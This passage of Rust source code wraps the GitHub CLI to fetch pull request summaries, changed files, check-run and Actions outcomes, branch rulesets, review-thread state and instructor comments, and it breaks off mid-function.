#[derive(Clone, Debug, PartialEq, Eq, serde::Serialize)]
#[cfg_attr(test, derive(ts_rs::TS))]
pub struct PullSummary {
    pub pr: crate::workspaces::PullRequest,
    #[serde(skip)]
    pub checks_running: bool,
    pub mergeable: Mergeable,
    pub base: String,
    pub added: u64,
    pub removed: u64,
    pub changed: u64,
    pub files: Vec<PullFile>,
}

#[derive(Clone, Debug, PartialEq, Eq, serde::Serialize)]
#[cfg_attr(test, derive(ts_rs::TS))]
pub struct PullFile {
    pub path: String,
    pub added: u64,
    pub removed: u64,
}

#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct RawSummary {
    #[serde(flatten)]
    pull: crate::workspaces::ListedPull,
    mergeable: String,
    base_ref_name: String,
    additions: u64,
    deletions: u64,
    changed_files: u64,
    files: Option<Vec<RawPullFile>>,
}

#[derive(serde::Deserialize)]
struct RawPullFile {
    #[serde(alias = "filename")]
    path: String,
    additions: u64,
    deletions: u64,
}

impl From<RawPullFile> for PullFile {
    fn from(raw: RawPullFile) -> Self {
        Self {
            path: raw.path,
            added: raw.additions,
            removed: raw.deletions,
        }
    }
}

pub fn pull_request_summary<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    number: u64,
) -> Result<PullSummary, TrackerError> {
    let args = vec![
        "pr".to_string(),
        "view".into(),
        number.to_string(),
        "--repo".into(),
        repo.into(),
        "--json".into(),
        format!(
            "{},mergeable,baseRefName,additions,deletions,changedFiles,files",
            crate::workspaces::PULL_FIELDS
        ),
    ];
    let expected = "an object with a pull request's state, checks and files";
    let raw: RawSummary = gh_json(gh, &args, expected)?;
    let checks_running = raw.pull.checks_running();
    let pr =
        crate::workspaces::listed_pull(raw.pull).ok_or_else(|| parse_error(&args, expected))?;
    Ok(PullSummary {
        pr,
        checks_running,
        mergeable: Mergeable::named(&raw.mergeable),
        base: raw.base_ref_name,
        added: raw.additions,
        removed: raw.deletions,
        changed: raw.changed_files,
        files: raw
            .files
            .unwrap_or_default()
            .into_iter()
            .map(PullFile::from)
            .collect(),
    })
}

fn listed_on_head<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    head: &str,
    state: &str,
) -> Result<Vec<RawListedPullRequest>, TrackerError> {
    if !is_plain_ref_name(head) {
        return Err(invalid_argument(head, "a plain branch name"));
    }
    let args = vec![
        "pr".to_string(),
        "list".into(),
        "--repo".into(),
        repo.into(),
        "--state".into(),
        state.into(),
        "--head".into(),
        head.into(),
        "--limit".into(),
        "100".into(),
        "--json".into(),
        PR_LIST_FIELDS.into(),
    ];
    gh_json(gh, &args, "a JSON array of pull requests")
}

pub fn branch_merged<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    branch: &str,
) -> Result<bool, TrackerError> {
    Ok(listed_on_head(gh, repo, branch, "merged")?
        .iter()
        .any(|pull| !pull.is_cross_repository))
}

/// The open pull requests from a branch named `head`, forks included.
pub fn open_pull_requests_on_head<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    head: &str,
) -> Result<Vec<OpenPullRequest>, TrackerError> {
    Ok(listed_on_head(gh, repo, head, "open")?
        .into_iter()
        .map(|node| OpenPullRequest {
            number: node.number,
            url: node.url,
            head_ref: node.head_ref_name,
            base_ref: node.base_ref_name,
            cross_repository: node.is_cross_repository,
            author: match node.author {
                Some(author) if !author.login.is_empty() => {
                    if author.typename.as_deref() == Some("Bot") {
                        Some(format!("app/{}", author.login))
                    } else {
                        Some(author.login)
                    }
                }
                _ => None,
            },
        })
        .collect())
}

pub const CLOSING_PRS_QUERY: &str = "query($owner: String!, $name: String!, $number: Int!) { repository(owner: $owner, name: $name) { issue(number: $number) { closedByPullRequestsReferences(first: 50, includeClosedPrs: false) { nodes { number url state headRefName baseRefName isCrossRepository author { __typename login } } } } } }";

pub fn open_pull_requests_closing<G: Gh + ?Sized>(
    tracker: &G,
    repo: &str,
    issue: u64,
) -> Result<Vec<OpenPullRequest>, TrackerError> {
    #[derive(serde::Deserialize)]
    struct Answer {
        data: Data,
    }
    #[derive(serde::Deserialize)]
    struct Data {
        repository: Repository,
    }
    #[derive(serde::Deserialize)]
    struct Repository {
        issue: ClosingIssue,
    }
    #[derive(serde::Deserialize)]
    struct ClosingIssue {
        #[serde(rename = "closedByPullRequestsReferences")]
        closed_by: Nodes,
    }
    #[derive(serde::Deserialize)]
    struct Nodes {
        nodes: Vec<Listed>,
    }
    #[derive(serde::Deserialize)]
    struct Listed {
        number: u64,
        url: String,
        state: String,
        #[serde(rename = "headRefName")]
        head_ref_name: String,
        #[serde(rename = "baseRefName")]
        base_ref_name: String,
        #[serde(rename = "isCrossRepository")]
        is_cross_repository: bool,
        #[serde(default)]
        author: Option<Author>,
    }
    #[derive(serde::Deserialize)]
    struct Author {
        login: String,
        #[serde(rename = "__typename", default)]
        typename: Option<String>,
    }
    let args = issue_query_args(repo, CLOSING_PRS_QUERY, issue)?;
    let answer: Answer = gh_json(
        tracker,
        &args,
        "a GraphQL response with the issue's closing pull requests",
    )?;
    Ok(answer
        .data
        .repository
        .issue
        .closed_by
        .nodes
        .into_iter()
        .filter(|node| node.state == "OPEN")
        .map(|node| OpenPullRequest {
            number: node.number,
            url: node.url,
            head_ref: node.head_ref_name,
            base_ref: node.base_ref_name,
            cross_repository: node.is_cross_repository,
            author: node
                .author
                .filter(|author| !author.login.is_empty())
                .map(|author| {
                    if author.typename.as_deref() == Some("Bot") {
                        format!("app/{}", author.login)
                    } else {
                        author.login
                    }
                }),
        })
        .collect())
}

/// How each check in `names` stands on the commit `sha`.
pub fn checks<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    sha: &str,
    names: &[String],
) -> Result<Vec<CheckStatus>, TrackerError> {
    if !is_commit_id(sha) {
        return Err(invalid_argument(sha, "a full commit id"));
    }
    let args = vec![
        "api".to_string(),
        format!("repos/{repo}/commits/{sha}/check-runs?per_page=100&filter=latest"),
        "--paginate".into(),
        "--jq".into(),
        "[.check_runs[] | {name, status, conclusion, html_url}]".into(),
    ];
    let runs: Vec<RawCheckRun> = gh_pages(gh, &args, "JSON arrays of check runs")?;
    let statuses = names
        .iter()
        .map(|name| {
            let mut found: Option<CheckStatus> = None;
            for run in runs.iter().filter(|run| &run.name == name) {
                let (state, conclusion) = check_outcome(&run.status, run.conclusion.as_deref());
                if found
                    .as_ref()
                    .is_none_or(|f| check_rank(state) > check_rank(f.state))
                {
                    // A link that does not point at GitHub is not passed on.
                    let url = run
                        .html_url
                        .as_ref()
                        .filter(|url| crate::git_auth::github_page(url))
                        .cloned();
                    found = Some(CheckStatus {
                        name: name.clone(),
                        state,
                        conclusion,
                        url,
                    });
                }
            }
            found.unwrap_or_else(|| CheckStatus {
                name: name.clone(),
                state: CheckState::Missing,
                conclusion: String::new(),
                url: None,
            })
        })
        .collect();
    Ok(rerun_pending(gh, repo, statuses))
}

/// The most files GitHub lists for a pull request; a list this long may be cut short.
pub const MAX_LISTED_FILES: usize = 3000;

/// One file a pull request changes.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ChangedFile {
    pub filename: String,
    /// The path before a rename.
    pub previous_filename: Option<String>,
}

/// The files a pull request changes, and whether GitHub listed them all.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ChangedFiles {
    pub files: Vec<ChangedFile>,
    /// False at `MAX_LISTED_FILES` entries or more.
    pub complete: bool,
}

#[derive(serde::Deserialize)]
struct RawChangedFile {
    filename: String,
    #[serde(default)]
    previous_filename: Option<String>,
}

/// The files pull request `pr` changes. A blank path in the answer is an unreadable answer.
pub fn pull_request_files<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    pr: u64,
) -> Result<ChangedFiles, TrackerError> {
    let args = vec![
        "api".to_string(),
        format!("repos/{repo}/pulls/{pr}/files?per_page=100"),
        "--paginate".into(),
        "--jq".into(),
        "[.[] | {filename, previous_filename}]".into(),
    ];
    let raw: Vec<RawChangedFile> = gh_pages(gh, &args, "JSON arrays of changed files")?;
    if raw
        .iter()
        .any(|f| f.filename.is_empty() || f.previous_filename.as_deref() == Some(""))
    {
        return Err(parse_error(
            &args,
            "JSON arrays of changed files (one had a blank path)",
        ));
    }
    let complete = raw.len() < MAX_LISTED_FILES;
    let files = raw
        .into_iter()
        .map(|f| ChangedFile {
            filename: f.filename,
            previous_filename: f.previous_filename,
        })
        .collect();
    Ok(ChangedFiles { files, complete })
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct PullChange {
    pub title: String,
    pub files: Vec<PullFile>,
}

#[derive(serde::Deserialize)]
struct RawTitle {
    title: String,
}

pub fn pull_request_change<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    pr: u64,
) -> Result<PullChange, TrackerError> {
    let title: RawTitle = gh_json(
        gh,
        &[
            "api".to_owned(),
            format!("repos/{repo}/pulls/{pr}"),
            "--jq".to_owned(),
            "{title}".to_owned(),
        ],
        "a pull request with its title",
    )?;
    let files: Vec<RawPullFile> = gh_pages(
        gh,
        &[
            "api".to_owned(),
            format!("repos/{repo}/pulls/{pr}/files?per_page=100"),
            "--paginate".to_owned(),
            "--jq".to_owned(),
            "[.[] | {filename, additions, deletions}]".to_owned(),
        ],
        "JSON arrays of changed files with their lines",
    )?;
    Ok(PullChange {
        title: title.title,
        files: files.into_iter().map(PullFile::from).collect(),
    })
}

/// The id of the GitHub Actions app, as `app.id` on any Actions check run shows.
pub const ACTIONS_APP_ID: u64 = 15368;

#[derive(serde::Deserialize)]
struct RawActionsRun {
    name: String,
    status: String,
    #[serde(default)]
    conclusion: Option<String>,
    #[serde(default)]
    html_url: Option<String>,
    #[serde(default)]
    app_id: Option<u64>,
}

/// The state one Actions run decides: only `success` passes.
fn actions_outcome(status: &str, conclusion: Option<&str>) -> (CheckState, String) {
    if status != "completed" {
        return (CheckState::Pending, status.to_string());
    }
    match conclusion {
        Some("success") => (CheckState::Passed, "success".to_string()),
        Some("skipped") => (CheckState::Missing, "skipped".to_string()),
        other => (CheckState::Failed, other.unwrap_or("completed").to_string()),
    }
}

/// How each check in `names` stands on the commit `sha`, by the GitHub Actions runs alone. A run
/// passes only when it completed with `success`; a run another app made is not counted.
pub fn actions_checks<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    sha: &str,
    names: &[String],
) -> Result<Vec<CheckStatus>, TrackerError> {
    if !is_commit_id(sha) {
        return Err(invalid_argument(sha, "a full commit id"));
    }
    let args = vec![
        "api".to_string(),
        format!(
            "repos/{repo}/commits/{sha}/check-runs?per_page=100&filter=latest&app_id={ACTIONS_APP_ID}"
        ),
        "--paginate".into(),
        "--jq".into(),
        "[.check_runs[] | {name, status, conclusion, html_url, app_id: .app.id}]".into(),
    ];
    let runs: Vec<RawActionsRun> = gh_pages(gh, &args, "JSON arrays of check runs")?;
    let statuses = names
        .iter()
        .map(|name| {
            let mut found: Option<CheckStatus> = None;
            let ours = runs
                .iter()
                .filter(|run| &run.name == name && run.app_id == Some(ACTIONS_APP_ID));
            for run in ours {
                let (state, conclusion) = actions_outcome(&run.status, run.conclusion.as_deref());
                if found
                    .as_ref()
                    .is_none_or(|f| check_rank(state) > check_rank(f.state))
                {
                    // A link that does not point at GitHub is not passed on.
                    let url = run
                        .html_url
                        .as_ref()
                        .filter(|url| crate::git_auth::github_page(url))
                        .cloned();
                    found = Some(CheckStatus {
                        name: name.clone(),
                        state,
                        conclusion,
                        url,
                    });
                }
            }
            found.unwrap_or_else(|| CheckStatus {
                name: name.clone(),
                state: CheckState::Missing,
                conclusion: String::new(),
                url: None,
            })
        })
        .collect();
    Ok(rerun_pending(gh, repo, statuses))
}

#[derive(serde::Deserialize)]
struct RawAttempt {
    #[serde(default)]
    status: Option<String>,
    #[serde(default)]
    run_attempt: Option<u64>,
}

fn actions_job(repo: &str, url: &str) -> Option<(u64, u64)> {
    if !crate::git_auth::github_page(url) {
        return None;
    }
    let path = url.split(['?', '#']).next()?;
    let parts: Vec<&str> = path.splitn(4, '/').nth(3)?.split('/').collect();
    let [owner, name, "actions", "runs", run, "job", job] = parts.as_slice() else {
        return None;
    };
    if !format!("{owner}/{name}").eq_ignore_ascii_case(repo) {
        return None;
    }
    let digits = |s: &str| !s.is_empty() && s.bytes().all(|b| b.is_ascii_digit());
    if !digits(run) || !digits(job) {
        return None;
    }
    Some((run.parse().ok()?, job.parse().ok()?))
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ChecksRule {
    pub ruleset: u64,
    pub contexts: Vec<String>,
    pub strict: bool,
}

#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct BranchRules {
    pub rulesets: Vec<u64>,
    pub checks: Vec<ChecksRule>,
}

#[derive(serde::Deserialize)]
struct RawRule {
    #[serde(rename = "type")]
    kind: String,
    ruleset_id: u64,
    #[serde(default)]
    parameters: Option<serde_json::Value>,
}

#[derive(serde::Deserialize)]
struct RawChecksRule {
    required_status_checks: Vec<RawContext>,
    strict_required_status_checks_policy: bool,
}

#[derive(serde::Deserialize)]
struct RawContext {
    context: String,
}

fn plan_has_no_rulesets(error: &TrackerError) -> bool {
    github_refusal(error).is_some_and(|(status, words)| {
        status == 403
            && words.starts_with("Upgrade to GitHub ")
            && words.ends_with(" to enable this feature.")
    })
}

pub fn branch_rules<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    branch: &str,
) -> Result<BranchRules, TrackerError> {
    let Some(path) = encode_branch(branch) else {
        return Err(invalid_argument(branch, "a branch name"));
    };
    let path = path.replace('/', "%2F");
    let args = vec![
        "api".to_string(),
        format!("repos/{repo}/rules/branches/{path}?per_page=100"),
        "--paginate".into(),
    ];
    let expected = "JSON arrays of a branch's rules";
    let raw: Vec<RawRule> = match gh_pages(gh, &args, expected) {
        Err(error) if plan_has_no_rulesets(&error) => return Ok(BranchRules::default()),
        read => read?,
    };
    let mut rules = BranchRules::default();
    for rule in raw {
        if !rules.rulesets.contains(&rule.ruleset_id) {
            rules.rulesets.push(rule.ruleset_id);
        }
        if rule.kind != "required_status_checks" {
            continue;
        }
        let checks: RawChecksRule = rule
            .parameters
            .and_then(|parameters| serde_json::from_value(parameters).ok())
            .ok_or_else(|| {
                parse_error(&args, "the checks a `required_status_checks` rule requires")
            })?;
        rules.checks.push(ChecksRule {
            ruleset: rule.ruleset_id,
            contexts: checks
                .required_status_checks
                .into_iter()
                .map(|check| check.context)
                .collect(),
            strict: checks.strict_required_status_checks_policy,
        });
    }
    Ok(rules)
}

#[derive(Clone, Debug, PartialEq, Eq, serde::Deserialize)]
pub struct RulesetView {
    pub name: String,
    #[serde(default)]
    pub current_user_can_bypass: Option<String>,
}

pub fn ruleset<G: Gh + ?Sized>(gh: &G, repo: &str, id: u64) -> Result<RulesetView, TrackerError> {
    let args = vec!["api".to_string(), format!("repos/{repo}/rulesets/{id}")];
    gh_json(gh, &args, "a ruleset with a name")
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct PullToMerge {
    pub author: Option<Actor>,
    pub open: bool,
    pub draft: bool,
    pub merged: bool,
    pub merged_by: Option<Actor>,
    pub merge_commit_sha: Option<String>,
    pub head_sha: String,
    pub head_repo: Option<String>,
    pub base_ref: String,
    pub mergeable: Mergeable,
}

#[derive(serde::Deserialize)]
struct RestActor {
    login: String,
    #[serde(rename = "type", default)]
    kind: Option<String>,
}

impl From<RestActor> for Actor {
    fn from(actor: RestActor) -> Self {
        Self {
            typename: actor.kind,
            login: actor.login,
        }
    }
}

#[derive(serde::Deserialize)]
struct RestRepo {
    full_name: String,
}

#[derive(serde::Deserialize)]
struct RestHead {
    sha: String,
    repo: Option<RestRepo>,
}

#[derive(serde::Deserialize)]
struct RestBase {
    #[serde(rename = "ref")]
    name: String,
}

#[derive(serde::Deserialize)]
struct RestPull {
    user: Option<RestActor>,
    state: String,
    draft: bool,
    merged: bool,
    merged_by: Option<RestActor>,
    merge_commit_sha: Option<String>,
    mergeable: Option<bool>,
    head: RestHead,
    base: RestBase,
}

pub fn pull_to_merge<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    pr: u64,
) -> Result<PullToMerge, TrackerError> {
    let args = vec!["api".to_string(), format!("repos/{repo}/pulls/{pr}")];
    let raw: RestPull = gh_json(gh, &args, "a pull request")?;
    Ok(PullToMerge {
        author: raw.user.map(Actor::from),
        open: raw.state == "open",
        draft: raw.draft,
        merged: raw.merged,
        merged_by: raw.merged_by.map(Actor::from),
        merge_commit_sha: raw.merge_commit_sha,
        head_sha: raw.head.sha,
        head_repo: raw.head.repo.map(|repo| repo.full_name),
        base_ref: raw.base.name,
        mergeable: match raw.mergeable {
            Some(true) => Mergeable::Mergeable,
            Some(false) => Mergeable::Conflicting,
            None => Mergeable::Unknown,
        },
    })
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct RunPull {
    pub number: u64,
    pub base_ref: String,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct WorkflowRun {
    pub event: String,
    pub head_sha: String,
    pub head_branch: Option<String>,
    pub head_repo: Option<String>,
    pub pulls: Vec<RunPull>,
}

#[derive(serde::Deserialize)]
struct RawRunPull {
    number: u64,
    base: RestBase,
}

#[derive(serde::Deserialize)]
struct RawWorkflowRun {
    event: String,
    head_sha: String,
    head_branch: Option<String>,
    head_repository: Option<RestRepo>,
    pull_requests: Vec<RawRunPull>,
}

pub fn workflow_run<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    check_url: &str,
) -> Result<WorkflowRun, TrackerError> {
    let Some((run, _)) = actions_job(repo, check_url) else {
        return Err(invalid_argument(
            check_url,
            "the page of a job of this repo's workflow run",
        ));
    };
    let args = vec![
        "api".to_string(),
        format!("repos/{repo}/actions/runs/{run}"),
    ];
    let raw: RawWorkflowRun = gh_json(gh, &args, "a workflow run")?;
    Ok(WorkflowRun {
        event: raw.event,
        head_sha: raw.head_sha,
        head_branch: raw.head_branch,
        head_repo: raw.head_repository.map(|repo| repo.full_name),
        pulls: raw
            .pull_requests
            .into_iter()
            .map(|pull| RunPull {
                number: pull.number,
                base_ref: pull.base.name,
            })
            .collect(),
    })
}

const PULL_HEAD_QUERY: &str = "query($owner: String!, $name: String!, $number: Int!) { repository(owner: $owner, name: $name) { pullRequest(number: $number) { headRefName timelineItems(first: 1, itemTypes: [BASE_REF_CHANGED_EVENT, AUTOMATIC_BASE_CHANGE_SUCCEEDED_EVENT]) { nodes { __typename } } headRef { associatedPullRequests(first: 2, states: [OPEN, CLOSED, MERGED]) { nodes { number } } } } } }";

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct PullHead {
    pub branch: String,
    pub retargeted: bool,
    pub shared: bool,
    pub gone: bool,
}

#[derive(serde::Deserialize)]
struct Nodes<N> {
    nodes: Vec<N>,
}

#[derive(serde::Deserialize)]
struct NumberNode {
    number: u64,
}

#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct RawHeadRef {
    associated_pull_requests: Nodes<NumberNode>,
}

#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct RawPullHead {
    head_ref_name: String,
    timeline_items: Nodes<serde_json::Value>,
    head_ref: Option<RawHeadRef>,
}

#[derive(serde::Deserialize)]
struct PullHeadAnswer {
    data: PullHeadData,
}

#[derive(serde::Deserialize)]
struct PullHeadData {
    repository: PullHeadRepository,
}

#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct PullHeadRepository {
    pull_request: Option<RawPullHead>,
}

pub fn pull_head<G: Gh + ?Sized>(gh: &G, repo: &str, pr: u64) -> Result<PullHead, TrackerError> {
    let expected = "a GraphQL response with a pull request's head branch";
    let args = issue_query_args(repo, PULL_HEAD_QUERY, pr)?;
    let answer: PullHeadAnswer = gh_json(gh, &args, expected)?;
    let Some(pull) = answer.data.repository.pull_request else {
        return Err(parse_error(&args, expected));
    };
    Ok(PullHead {
        branch: pull.head_ref_name,
        retargeted: !pull.timeline_items.nodes.is_empty(),
        gone: pull.head_ref.is_none(),
        shared: pull.head_ref.is_some_and(|head| {
            head.associated_pull_requests
                .nodes
                .iter()
                .any(|other| other.number != pr)
        }),
    })
}

const THREADS_QUERY: &str = "query($owner: String!, $name: String!, $number: Int!, $after: String) { repository(owner: $owner, name: $name) { pullRequest(number: $number) { reviewThreads(first: 100, after: $after) { pageInfo { hasNextPage endCursor } nodes { isResolved comments(first: 1) { totalCount nodes { body author { __typename login } } } } } } } }";

const LATEST_REVIEWS_QUERY: &str = "query($owner: String!, $name: String!, $number: Int!, $after: String) { repository(owner: $owner, name: $name) { pullRequest(number: $number) { latestOpinionatedReviews(first: 100, after: $after) { pageInfo { hasNextPage endCursor } nodes { state author { login } } } } } }";

const CHANGES_REQUESTED: &str = "CHANGES_REQUESTED";

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct LatestReview {
    pub reviewer: Option<String>,
    pub state: String,
}

#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct ReviewState {
    pub threads: Vec<bool>,
    pub reviews: Vec<LatestReview>,
}

impl ReviewState {
    pub fn unresolved_threads(&self) -> u32 {
        let unresolved = self.threads.iter().filter(|resolved| !**resolved).count();
        u32::try_from(unresolved).unwrap_or(u32::MAX)
    }

    pub fn changes_requested(&self) -> u32 {
        let asking = self
            .reviews
            .iter()
            .filter(|review| review.state == CHANGES_REQUESTED)
            .count();
        u32::try_from(asking).unwrap_or(u32::MAX)
    }
}

#[derive(serde::Deserialize)]
struct ForwardAnswer<N> {
    data: ForwardData<N>,
}

#[derive(serde::Deserialize)]
struct ForwardData<N> {
    repository: ForwardRepository<N>,
}

#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct ForwardRepository<N> {
    pull_request: Option<ForwardPull<N>>,
}

#[derive(serde::Deserialize)]
struct ForwardPull<N> {
    #[serde(alias = "reviewThreads", alias = "latestOpinionatedReviews")]
    page: ForwardPage<N>,
}

#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct ForwardPage<N> {
    page_info: ForwardPageInfo,
    nodes: Vec<N>,
}

#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct ForwardPageInfo {
    has_next_page: bool,
    end_cursor: Option<String>,
}

fn every_page<N, G>(gh: &G, repo: &str, pr: u64, query: &str) -> Result<Vec<N>, TrackerError>
where
    N: DeserializeOwned,
    G: Gh + ?Sized,
{
    let first = issue_query_args(repo, query, pr)?;
    let expected = "a GraphQL response with a pull request's review state";
    let mut all = Vec::new();
    let mut after: Option<String> = None;
    loop {
        let mut args = first.clone();
        if let Some(after) = &after {
            args.push("-f".into());
            args.push(format!("after={after}"));
        }
        let answer: ForwardAnswer<N> = gh_json(gh, &args, expected)?;
        let Some(pull) = answer.data.repository.pull_request else {
            return Err(parse_error(&args, expected));
        };
        all.extend(pull.page.nodes);
        let info = pull.page.page_info;
        if !info.has_next_page {
            return Ok(all);
        }
        if info.end_cursor.is_none() || info.end_cursor == after {
            return Err(parse_error(&args, "a cursor to the next page"));
        }
        after = info.end_cursor;
    }
}

#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct RawThread {
    is_resolved: bool,
    #[serde(default)]
    comments: serde_json::Value,
}

#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct RawThreadComments {
    #[serde(default)]
    total_count: u64,
    #[serde(default)]
    nodes: Vec<RawThreadComment>,
}

#[derive(serde::Deserialize)]
struct RawThreadComment {
    #[serde(default)]
    body: String,
    #[serde(default)]
    author: Option<RawThreadAuthor>,
}

#[derive(serde::Deserialize)]
struct RawThreadAuthor {
    #[serde(rename = "__typename", default)]
    typename: String,
    #[serde(default)]
    login: String,
}

impl RawThread {
    fn counts_as_resolved(self, bots: &[String]) -> bool {
        self.is_resolved
            || serde_json::from_value::<RawThreadComments>(self.comments)
                .is_ok_and(|comments| comments.is_closed_finding(bots))
    }
}

impl RawThreadComments {
    fn is_closed_finding(&self, bots: &[String]) -> bool {
        let Some(first) = self.nodes.first() else {
            return false;
        };
        let by_own_app = first.author.as_ref().is_some_and(|author| {
            author.typename == "Bot"
                && bots
                    .iter()
                    .any(|bot| is_app_bot(&author.login, Some("Bot"), bot))
        });
        self.total_count == 1 && by_own_app && is_closed_finding(&first.body)
    }
}

fn is_lower_hex(text: &str) -> bool {
    text.bytes()
        .all(|byte| matches!(byte, b'0'..=b'9' | b'a'..=b'f'))
}

fn is_finding_marker(line: &str) -> bool {
    line.strip_prefix("<!-- review-gate-v2:finding ")
        .and_then(|rest| rest.strip_suffix(" -->"))
        .and_then(|rest| rest.split_once(' '))
        .is_some_and(|(epoch, id)| {
            epoch.len() == 40
                && is_lower_hex(epoch)
                && !id.is_empty()
                && !id.contains(|c: char| c.is_ascii_whitespace() || c == '>')
        })
}

fn is_closed_finding(body: &str) -> bool {
    let body = body.replace("\r\n", "\n");
    let Some((marker, rest)) = body.trim_start().split_once('\n') else {
        return false;
    };
    let mut paragraphs = rest
        .split("\n\n")
        .map(str::trim)
        .filter(|paragraph| !paragraph.is_empty());
    let Some(title) = paragraphs.next() else {
        return false;
    };
    let closes = |paragraph: &str| {
        paragraph.starts_with("settled:")
            || paragraph
                .strip_prefix("fixed in ")
                .is_some_and(|sha| (7..=40).contains(&sha.len()) && is_lower_hex(sha))
    };
    is_finding_marker(marker.trim()) && (title.ends_with(" · nit") || paragraphs.any(closes))
}

#[derive(serde::Deserialize)]
struct RawReview {
    state: String,
    author: Option<RawLogin>,
}

pub fn review_state<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    pr: u64,
    bots: &[String],
) -> Result<ReviewState, TrackerError> {
    let threads: Vec<RawThread> = every_page(gh, repo, pr, THREADS_QUERY)?;
    let reviews: Vec<RawReview> = every_page(gh, repo, pr, LATEST_REVIEWS_QUERY)?;
    Ok(ReviewState {
        threads: threads
            .into_iter()
            .map(|thread| thread.counts_as_resolved(bots))
            .collect(),
        reviews: reviews
            .into_iter()
            .map(|review| LatestReview {
                reviewer: review.author.map(|author| author.login),
                state: review.state,
            })
            .collect(),
    })
}

#[derive(serde::Deserialize)]
struct Written {
    #[serde(default)]
    id: Option<u64>,
    #[serde(default)]
    node_id: Option<String>,
    #[serde(default)]
    submitted_at: Option<String>,
    #[serde(default)]
    user: Option<RestUser>,
    #[serde(default)]
    state: Option<String>,
    #[serde(default)]
    body: Option<String>,
    #[serde(default)]
    updated_at: Option<String>,
}

impl Written {
    fn bare_approval(&self) -> bool {
        let body = self.body.as_deref().unwrap_or_default();
        self.state.as_deref() == Some("APPROVED") && body.trim().is_empty()
    }

    fn is_theirs(&self, instructors: &[String]) -> bool {
        let login = self.user.as_ref().map(|user| user.login.as_str());
        is_instructor(login, instructors) && !self.bare_approval()
    }

    fn carries_a_decision(&self) -> bool {
        let body = self.body.as_deref().unwrap_or_default();
        body.lines().any(|line| decision::is_marker(line.trim()))
    }

    fn word(
        &self,
        kind: &str,
        place: &str,
        edited: &HashMap<String, Option<String>>,
    ) -> Result<Word, TrackerError> {
        let missing = |what: &str| {
            let expected = format!("{what} of what was written on {place}");
            parse_error(&["api".to_string()], &expected)
        };
        let at = if kind == REVIEW {
            let node = self.node_id.as_deref().ok_or_else(|| missing("the id"))?;
            let last = edited.get(node).ok_or_else(|| missing("the edits"))?;
            let pending = (self.state.as_deref() == Some(PENDING)).then_some("pending");
            last.as_deref().or(self.submitted_at.as_deref()).or(pending)
        } else {
            self.updated_at.as_deref()
        };
        let at = at.ok_or_else(|| missing("the time"))?;
        let id = self.id.ok_or_else(|| missing("the id"))?;
        let who = self.user.as_ref().map_or(UNNAMED, |user| &user.login);
        let did = if self.carries_a_decision() {
            "posted a decision for a person on"
        } else if kind == REVIEW {
            "reviewed"
        } else {
            "commented on"
        };
        Ok(Word {
            key: format!("{kind}:{id}@{at}"),
            text: format!("{who} {did} {place}."),
        })
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum InstructorWords {
    Nothing,
    Written,
    ReadyNotShown,
}

pub fn instructor_wrote<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    issue: u64,
    pr: u64,
    instructors: &[String],
) -> Result<InstructorWords, TrackerError> {
    let theirs = |mut rows: Vec<Written>| {
        rows.retain(|row| row.is_theirs(instructors));
        rows
    };
    for (_, path) in lists_of(repo, pr) {
        if !theirs(written_rows(gh, path)?).is_empty() {
            return Ok(InstructorWords::Written);
        }
    }
    let on_the_issue = theirs(written_rows(gh, issue_list(repo, issue))?);
    let found = read_history(gh, repo, issue)?;
    let Some(ready) = first_ready(&found) else {
        return Ok(InstructorWords::ReadyNotShown);
    };
    let commented = on_the_issue
        .iter()
        .any(|row| row.updated_at.as_deref().is_none_or(|at| at >= ready));
    let changed = !issue_changes(&found, ready, instructors).is_empty();
    Ok(
        if commented || changed || !edits_whole_since(&found, ready) {
            InstructorWords::Written
        } else {
            InstructorWords::Nothing
        },
    )
}

const REVIEW: &str = "review";
const INLINE: &str = "inline";
const COMMENT: &str = "comment";
const PENDING: &str = "PENDING";

fn lists_of(repo: &str, pr: u64) -> [(&'static str, String); 3] {
    [
        (
            REVIEW,
            format!("repos/{repo}/pulls/{pr}/reviews?per_page=100"),
        ),
        (
            INLINE,
            format!("repos/{repo}/pulls/{pr}/comments?per_page=100"),
        ),
        (COMMENT, issue_list(repo, pr)),
    ]
}

fn issue_list(repo: &str, issue: u64) -> String {
    format!("repos/{repo}/issues/{issue}/comments?per_page=100")
}

fn written_rows<G: Gh + ?Sized>(gh: &G, path: String) -> Result<Vec<Written>, TrackerError> {
    let args = ["api".to_string(), path, "--paginate".to_string()];
    let rows: Vec<Written> = gh_pages(gh, &args, "JSON arrays of what was written")?;
    for row in &rows {
        for (name, at) in [
            ("updated_at", &row.updated_at),
            ("submitted_at", &row.submitted_at),
        ] {
            if let Some(at) = at {
                require_utc_second(&args, name, at)?;
            }
        }
